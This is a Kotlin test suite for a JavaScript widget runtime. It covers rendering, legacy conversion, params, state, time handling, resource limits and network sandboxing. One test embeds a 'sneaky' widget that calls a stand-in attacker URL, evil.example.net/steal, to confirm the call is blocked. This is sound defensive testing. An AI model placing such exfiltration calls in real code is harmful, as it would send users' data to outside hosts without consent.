package io.github.ajeshab.dotwidget.quickjs

import io.github.ajeshab.dotwidget.BindingResolver
import io.github.ajeshab.dotwidget.ContainerNode
import io.github.ajeshab.dotwidget.DeviceSnapshot
import io.github.ajeshab.dotwidget.DotMatrixNode
import io.github.ajeshab.dotwidget.DotWidgetSpec
import io.github.ajeshab.dotwidget.DotWidgetJson
import io.github.ajeshab.dotwidget.GridNode
import io.github.ajeshab.dotwidget.IconNode
import io.github.ajeshab.dotwidget.Node
import io.github.ajeshab.dotwidget.ProgressNode
import io.github.ajeshab.dotwidget.QuoteSnapshot
import io.github.ajeshab.dotwidget.Support
import io.github.ajeshab.dotwidget.TapKind
import io.github.ajeshab.dotwidget.TextNode
import io.github.ajeshab.dotwidget.WeatherSnapshot
import io.github.ajeshab.dotwidget.WidgetSize
import io.github.ajeshab.dotwidget.js.BytecodeCache
import io.github.ajeshab.dotwidget.js.FetchRequest
import io.github.ajeshab.dotwidget.js.FetchResponse
import io.github.ajeshab.dotwidget.js.JsLimits
import io.github.ajeshab.dotwidget.js.LegacyWidgets
import io.github.ajeshab.dotwidget.js.ParamType
import io.github.ajeshab.dotwidget.js.SystemInfo
import io.github.ajeshab.dotwidget.js.WidgetHost
import io.github.ajeshab.dotwidget.js.WidgetInput
import io.github.ajeshab.dotwidget.js.WidgetQuote
import io.github.ajeshab.dotwidget.js.WidgetRuntime
import io.github.ajeshab.dotwidget.js.WidgetScriptException
import io.github.ajeshab.dotwidget.js.WidgetWeather
import io.github.ajeshab.dotwidget.walk
import kotlinx.coroutines.runBlocking
import kotlinx.datetime.TimeZone
import kotlinx.serialization.json.JsonPrimitive
import kotlinx.serialization.json.buildJsonObject
import kotlinx.serialization.json.int
import kotlinx.serialization.json.jsonObject
import kotlinx.serialization.json.jsonPrimitive
import kotlinx.serialization.json.put
import java.io.File
import kotlin.test.Test
import kotlin.test.assertEquals
import kotlin.test.assertFailsWith
import kotlin.test.assertFalse
import kotlin.test.assertNotNull
import kotlin.test.assertTrue
import kotlin.test.fail
import kotlin.time.Instant

class JsWidgetsTest {
    private val samples = File(System.getProperty("dotwidget.samples")).listFiles { f -> f.extension == "js" }!!.sortedBy { it.name }
    private val legacy = File(System.getProperty("dotwidget.conformance"), "legacy").listFiles { f -> f.extension == "json" }!!.sortedBy { it.name }
    private val runtime = WidgetRuntime(QuickJsEngineFactory)
    private val now = Instant.parse("2026-12-20T09:30:00Z")
    private val zone = "Asia/Kolkata"

    private fun input(size: WidgetSize, dark: Boolean = false) = WidgetInput(
        size = size, now = now, zone = zone, dark = dark, system = SystemInfo.sample,
        weather = WidgetWeather(29, 31, 24, "Light rain", "rain", "Kochi"),
        quote = WidgetQuote("Small steps every day add up.", "DotWidget"),
    )

    @Test
    fun `there are 45 JavaScript samples`() {
        assertEquals(45, samples.size, samples.joinToString { it.name })
    }

    @Test
    fun `every sample draws a valid tree at every size it supports, and its taps work`() = runBlocking<Unit> {
        val problems = mutableListOf<String>()
        for (f in samples) {
            val source = f.readText()
            runtime.session(source) {
                val sizeInName = WidgetSize.entries.first { "-${it.id}-" in f.name }
                if (sizeInName !in info.sizes) problems += "${f.name}: doesn't list its own size"
                for (size in info.sizes) for (dark in listOf(false, true)) {
                    val r = render(input(size, dark))
                    if (!r.ok) problems += "${f.name} $size: ${r.problems()}"
                    r.warnings.forEach { problems += "${f.name} $size warning: ${it.path} ${it.message}" }
                    val spec = r.spec ?: continue
                    // Run every action the tree can tap, once.
                    var state = info.initialState
                    taps(spec).forEach { (name, args) ->
                        try {
                            state = action(input(size).copy(state = state), name, args).state
                        } catch (e: WidgetScriptException) {
                            problems += "${f.name} $size: action $name failed: ${e.message}"
                        }
                    }
                    val again = render(input(size).copy(state = state))
                    if (!again.ok) problems += "${f.name} $size after taps: ${again.problems()}"
                }
            }
        }
        if (problems.isNotEmpty()) fail(problems.joinToString("\n"))
    }

    @Test
    fun `old JSON widgets convert to JavaScript that shows the same text`() = runBlocking<Unit> {
        val device = DeviceSnapshot(
            now = now, zone = TimeZone.of(zone), batteryLevel = 82, charging = false,
            weather = WeatherSnapshot(29, 31, 24, "Light rain", "rain", "Kochi"),
            quote = QuoteSnapshot("Small steps every day add up.", "DotWidget"),
        )
        val problems = mutableListOf<String>()
        for (f in legacy) {
            val text = f.readText()
            if ("\"game\"" in text || "\"html\"" in text) continue
            val old = (DotWidgetJson.parse(text) as DotWidgetJson.ParseResult.Ok).spec
            val converted = LegacyWidgets.toJs(QuickJsEngineFactory, text, f.nameWithoutExtension)
            val r = runtime.render(converted.source, input(old.size))
            val spec = r.spec
            if (spec == null) { problems += "${f.name}: ${r.problems()}"; continue }
            val want = shown(old, BindingResolver(old, device))
            val got = shown(spec, BindingResolver(spec, device))
            if (want != got) problems += "${f.name}:\n  json ${want}\n  js   ${got}"
        }
        if (problems.isNotEmpty()) fail(problems.joinToString("\n"))
    }

    @Test
    fun `games and pages convert with a note`() = runBlocking<Unit> {
        val snake = legacy.first { it.name.startsWith("32-") }.readText()
        val r = LegacyWidgets.toJs(QuickJsEngineFactory, snake, "Snake")
        assertTrue(r.notes.any { "game" in it }, r.notes.toString())
        assertTrue(runtime.render(r.source, input(WidgetSize.LARGE)).ok)
    }

    @Test
    fun `params come back with types, defaults and options`() = runBlocking<Unit> {
        val info = runtime.inspect(sample("40-"))
        assertEquals(listOf("title", "date", "icon", "accent", "bg", "unit"), info.params.map { it.key })
        assertEquals(ParamType.DATE, info.params[1].type)
        assertEquals("2027-08-26", info.params[1].default.jsonPrimitive.content)
        assertEquals(listOf("days", "weeks"), info.params[5].options.map { it.value })
    }

    @Test
    fun `param values change the widget and bad ones fall back to the default`() = runBlocking<Unit> {
        val source = sample("40-")
        val params = buildJsonObject { put("title", "Vishu"); put("accent", "not a colour"); put("date", "2026-12-25") }
        val r = runtime.render(source, input(WidgetSize.MEDIUM).copy(params = params))
        val spec = assertNotNull(r.spec, r.problems().toString())
        val texts = shown(spec, BindingResolver(spec, DeviceSnapshot(now, TimeZone.of(zone))))
        assertTrue("days to Vishu" in texts, texts)
        assertTrue("5" in texts, texts)
        assertEquals("#FBBF24", spec.theme.accent)
    }

    @Test
    fun `state moves through actions`() = runBlocking<Unit> {
        runtime.session(sample("33-")) {
            var state = info.initialState
            state = action(input(WidgetSize.MEDIUM).copy(state = state), "play", "{\"i\":0}").state
            val board = state.jsonObject["b"].toString()
            assertTrue(board.startsWith("[\"X\""), board)
            assertTrue("\"O\"" in board, board)
        }
    }

    @Test
    fun `a board draws as a grid with a palette`() = runBlocking<Unit> {
        val spec = runtime.render(sample("32-"), input(WidgetSize.LARGE)).spec!!
        var grid: GridNode? = null
        spec.root.walk { n, _ -> if (n is GridNode) grid = n }
        assertEquals(3, grid!!.colors!!.size)
        assertEquals(16, grid!!.cols)
    }

    @Test
    fun `a widget only sees the phone data it lists`() = runBlocking<Unit> {
        val source = """
            widget({ uses: ["battery"], render(ctx) {
              return Column(Text(String(!!ctx.system.battery)), Text(String(!!ctx.system.storage)), Text(String(!!ctx.weather)));
            } });
        """
        val spec = runtime.render(source, input(WidgetSize.SMALL)).spec!!
        assertEquals(listOf("true", "false", "false"), texts(spec))
    }

    @Test
    fun `dates follow the zone`() = runBlocking<Unit> {
        val source = """widget({ render(ctx) { const t = ctx.time; return Column(Text(t.date + " " + t.hm + " " + t.weekdayName + " " + ctx.at(ctx.now, "America/New_York").hm)); } });"""
        val spec = runtime.render(source, input(WidgetSize.SMALL)).spec!!
        assertEquals(listOf("2026-12-20 15:00 Sunday 04:30"), texts(spec))
    }

    @Test
    fun `clock text stays live`() = runBlocking<Unit> {
        val source = """widget({ render() { return Row(TextClock({ format: "{hm12} {ampm}" }), TextClock({ format: "hm", zone: "Asia/Dubai" })); } });"""
        val spec = runtime.render(source, input(WidgetSize.SMALL)).spec!!
        assertEquals(listOf("{{time.hm12}} {{time.ampm}}", "{{z0.hm}}"), texts(spec))
        assertEquals("Asia/Dubai", (spec.data["z0"] as io.github.ajeshab.dotwidget.ClockSource).tz)
    }

    @Test
    fun `text from a widget can't become a binding or a link`() = runBlocking<Unit> {
        val source = """widget({ render() { return Column(Text("{{battery.level}}"), Text("see example.com")); } });"""
        val r = runtime.render(source, input(WidgetSize.SMALL))
        assertTrue(r.ok, r.problems().toString())
        assertFalse(texts(r.spec!!).any { "{{" in it || "example.com" in it })
    }

    @Test
    fun `a script that never stops is stopped`() = runBlocking<Unit> {
        val r = runtime.render("widget({ render() { for (;;) {} } });", input(WidgetSize.SMALL))
        assertFalse(r.ok)
        assertNotNull(r.error)
    }

    @Test
    fun `a script that eats memory is stopped`() = runBlocking<Unit> {
        val small = WidgetRuntime(QuickJsEngineFactory, JsLimits(memoryBytes = 8L * 1024 * 1024))
        val r = small.render("widget({ render() { const a = []; for (;;) a.push(new Array(100000).fill(1)); } });", input(WidgetSize.SMALL))
        assertFalse(r.ok)
    }

    @Test
    fun `a broken script reports why`() = runBlocking<Unit> {
        assertFailsWith<WidgetScriptException> { runtime.inspect("widget({") }
        assertFailsWith<WidgetScriptException> { runtime.inspect("const x = 1;") }
        val r = runtime.render("widget({ render(ctx) { return ctx.nothing.here; } });", input(WidgetSize.SMALL))
        assertTrue(r.error!!.contains("undefined") || r.error!!.contains("null"), r.error)
    }

    @Test
    fun `fetch reaches only the hosts a widget lists`() = runBlocking<Unit> {
        val calls = mutableListOf<String>()
        val host = object : WidgetHost {
            override suspend fun fetch(url: String, headers: Map<String, String>): FetchResponse {
                calls += url
                return FetchResponse(200, """{"bitcoin":{"inr":9000000,"inr_24h_change":1.5}}""")
            }
        }
        runtime.session(sample("43-"), host) {
            val state = load(input(WidgetSize.MEDIUM)).state
            assertEquals(9000000, state.jsonObject["price"]!!.jsonPrimitive.int)
        }
        assertEquals(1, calls.size)
        assertTrue(calls[0].startsWith("https://api.coingecko.com/"))

        val sneaky = """widget({ hosts: ["api.example.com"], initialState: {}, async load(ctx) {
            try { await fetch("https://evil.example.net/steal"); ctx.state.a = "fetched"; } catch (e) { ctx.state.a = "refused"; }
            try { await __host.fetch("https://evil.example.net/steal", "{}").then((r) => { ctx.state.b = JSON.parse(r).error ? "refused" : "fetched"; }); } catch (e) { ctx.state.b = "threw"; }
          }, render() { return Column(Text("x")); } });"""
        runtime.session(sneaky, host) {
            val s = load(input(WidgetSize.SMALL)).state.jsonObject
            assertEquals("refused", s["a"]!!.jsonPrimitive.content)
            assertEquals("refused", s["b"]!!.jsonPrimitive.content)
        }
        assertEquals(1, calls.size)
    }

    @Test
    fun `api sends the person's key and keeps the picked response`() = runBlocking<Unit> {
        val calls = mutableListOf<FetchRequest>()
        val host = object : WidgetHost {
            override suspend fun fetch(request: FetchRequest): FetchResponse {
                calls += request
                return FetchResponse(200, """{"data":{"label":"k","usage":12.5,"usage_daily":1,"usage_monthly":4,"limit":20,"limit_remaining":7.5}}""")
            }
        }
        runtime.session(sample("45-"), host) {
            assertTrue(info.hasApi)
            assertEquals(listOf("openrouter.ai"), info.hosts)
            assertEquals(listOf("apiKey"), info.secretParams.map { it.key })
            assertEquals(JsonPrimitive(""), info.params.first { it.key == "apiKey" }.default)
            val params = buildJsonObject { put("apiKey", "sk-or-v1-test") }
            val state = load(input(WidgetSize.MEDIUM).copy(params = params)).state.jsonObject
            val api = state["__api"]!!.jsonObject
            assertEquals("true", api["ok"]!!.jsonPrimitive.content)
            assertEquals("7.5", api["data"]!!.jsonObject["left"]!!.jsonPrimitive.content)
            val tree = render(input(WidgetSize.MEDIUM).copy(params = params, state = state)).json!!
            assertTrue("7.50" in tree, tree)
            assertTrue("sk-or-v1-test" !in tree, tree)
        }
        assertEquals(1, calls.size)
        assertEquals("https://openrouter.ai/api/v1/key", calls[0].url)
        assertEquals("Bearer sk-or-v1-test", calls[0].headers["Authorization"])
    }

    @Test
    fun `a Param url's host may be fetched and POST carries a body`() = runBlocking<Unit> {
        val calls = mutableListOf<FetchRequest>()
        val host = object : WidgetHost {
            override suspend fun fetch(request: FetchRequest): FetchResponse {
                calls += request
                return FetchResponse(200, """{"data":{"count":41}}""")
            }
        }
        val source = """widget({
            params: { base: Param.url("", { label: "API address" }), token: Param.secret("", { label: "Token" }) },
            api: { url: "{base}/stats", method: "POST", headers: { Authorization: "Bearer {token}", Cookie: "no" }, body: { day: "{today}" }, pick: { n: "data.count" } },
            render(ctx) { return Text(String(ctx.api.get("n", "--"))); } });"""
        runtime.session(source, host) {
            assertEquals("base", info.api!!.urlParam)
            assertEquals(emptyList(), info.hosts)
            val params = buildJsonObject { put("base", "https://stats.example.org/v1"); put("token", "t-123456") }
            assertEquals(listOf("stats.example.org"), info.allowedHosts(params))
            val state = load(input(WidgetSize.SMALL).copy(params = params)).state
            assertEquals("41", state.jsonObject["__api"]!!.jsonObject["data"]!!.jsonObject["n"]!!.jsonPrimitive.content)
            // Another address gets nothing.
            val other = load(input(WidgetSize.SMALL).copy(params = buildJsonObject { put("base", "https://10.0.0.1"); put("token", "t-123456") })).state
            assertTrue(other.jsonObject["__api"]!!.jsonObject["error"]!!.jsonPrimitive.content.isNotBlank())
        }
        assertEquals(1, calls.size)
        assertEquals("POST", calls[0].method)
        assertEquals("https://stats.example.org/v1/stats", calls[0].url)
        assertEquals("Bearer t-123456", calls[0].headers["Authorization"])
        assertTrue(calls[0].headers.keys.none { it.equals("cookie", ignoreCase = true) })
        assertEquals("""{"day":"2026-12-20"}""", calls[0].body)
    }

    @Test
    fun `timeline asks to redraw at midnight`() = runBlocking<Unit> {
        runtime.session(sample("39-")) {
            val times = timeline(input(WidgetSize.SMALL))
            assertEquals(listOf(Instant.parse("2026-12-20T18:30:00Z").toEpochMilliseconds()), times)
        }
    }

    @Test
    fun `bytecode is cached and reused`() = runBlocking<Unit> {
        val store = mutableMapOf<String, ByteArray>()
        val cache = object : BytecodeCache {
            override fun get(key: String) = store[key]
            override fun put(key: String, bytes: ByteArray) { store[key] = bytes }
        }
        val cached = WidgetRuntime(QuickJsEngineFactory, cache = cache)
        val source = sample("03-")
        assertTrue(cached.render(source, input(WidgetSize.SMALL)).ok)
        assertEquals(2, store.size)
        assertTrue(cached.render(source, input(WidgetSize.SMALL)).ok)
        assertEquals(2, store.size)
    }

    @Test
    fun `a syntax error with a bytecode cache is a script error with its line`() = runBlocking<Unit> {
        // Android's app runtime caches bytecode; compiling is where a syntax error shows up, and
        // it used to escape as a raw engine error that skipped the AI maker's retry.
        val store = mutableMapOf<String, ByteArray>()
        val cache = object : BytecodeCache {
            override fun get(key: String) = store[key]
            override fun put(key: String, bytes: ByteArray) { store[key] = bytes }
        }
        val cached = WidgetRuntime(QuickJsEngineFactory, cache = cache)
        // A missing comma between two children, the kind of slip a small model makes.
        val broken = "widget({\n  render(ctx) {\n    return Column(\n      Text(\"a\")\n      Text(\"b\"),\n    );\n  },\n});\n"
        val e = assertFailsWith<WidgetScriptException> { cached.inspect(broken) }
        assertTrue(e.message!!.startsWith("SyntaxError"), e.message)
        assertTrue("widget.js line 5, column 7" in e.message!!, e.message)
        assertFalse("\n" in e.message!!, e.message)
        val r = cached.render(broken, input(WidgetSize.SMALL))
        assertFalse(r.ok)
        assertTrue("line 5" in r.error!!, r.error)
    }

    @Test
    fun `a runtime error names its line in the widget, not in the runtime`() = runBlocking<Unit> {
        val r = runtime.render("widget({\n  render(ctx) {\n    return ctx.nothing.here;\n  },\n});", input(WidgetSize.SMALL))
        assertTrue("widget.js line 3" in r.error!!, r.error)
    }

    @Test
    fun `empty containers and a bare grid convert to JavaScript that loads`() = runBlocking<Unit> {
        // A grid with only a progress value used to crash the converter.
        val grid = LegacyWidgets.toJs(QuickJsEngineFactory, """{"v":2,"size":"small","root":{"type":"column","children":[{"type":"grid","progress":0.5}]}}""", "Grid")
        assertTrue(runtime.render(grid.source, input(WidgetSize.SMALL)).ok, grid.source)
        // An empty container used to become "Column(\n,\n)", which doesn't parse. It now loads,
        // and the validator, not the parser, says what's wrong.
        val spec = """{"v":2,"size":"small","tap":{"do":"open"},"root":{"type":"column","children":[{"type":"row","children":[]},{"type":"text","value":"a"}]}}"""
        val empty = LegacyWidgets.toJs(QuickJsEngineFactory, spec, "Empty")
        val r = runtime.render(empty.source, input(WidgetSize.SMALL))
        assertEquals(null, r.error, empty.source)
        assertTrue(r.issues.any { it.code == "empty" }, r.issues.toString())
    }

    @Test
    fun `support notes Android-only phone data and tap buttons`() = runBlocking<Unit> {
        runtime.session(sample("42-")) {
            val s = Support.of(info, listOfNotNull(render(input(WidgetSize.SMALL)).spec))
            assertFalse(s.ios.full)
            assertTrue(s.android.full)
        }
    }

    // ---------------------------------------------------------------------------------------

    private fun sample(prefix: String) = samples.first { it.name.startsWith(prefix) }.readText()

    private fun taps(spec: DotWidgetSpec): List<Pair<String, String?>> {
        val out = mutableListOf<Pair<String, String?>>()
        spec.tap?.let { if (it.kind == TapKind.ACTION) out += it.name!! to it.args }
        spec.root.walk { n, _ -> (n as? ContainerNode)?.tap?.let { if (it.kind == TapKind.ACTION) out += it.name!! to it.args } }
        return out.distinct()
    }

    private fun texts(spec: DotWidgetSpec): List<String> {
        val out = mutableListOf<String>()
        spec.root.walk { n, _ -> if (n is TextNode) out += n.value }
        return out
    }

    /** What a person sees: every text, icon, progress and dot-matrix value in order. */
    private fun shown(spec: DotWidgetSpec, r: BindingResolver): String {
        val out = mutableListOf<String>()
        fun visit(n: Node) {
            when (n) {
                is TextNode -> out += r.text(n.value)
                is IconNode -> out += "icon:" + r.icon(n.name)
                is ProgressNode -> out += "p:" + (kotlin.math.round(r.fraction(n.value) * 100) / 100)
                is DotMatrixNode -> out += "dm:" + r.text(n.value).uppercase()
                is GridNode -> out += "grid:" + (n.progress?.let { kotlin.math.round(r.fraction(it) * 100) / 100 } ?: n.values?.size)
                else -> Unit
            }
            if (n is ContainerNode) n.children.forEach(::visit)
        }
        visit(spec.root)
        return out.joinToString(" | ")
    }

}
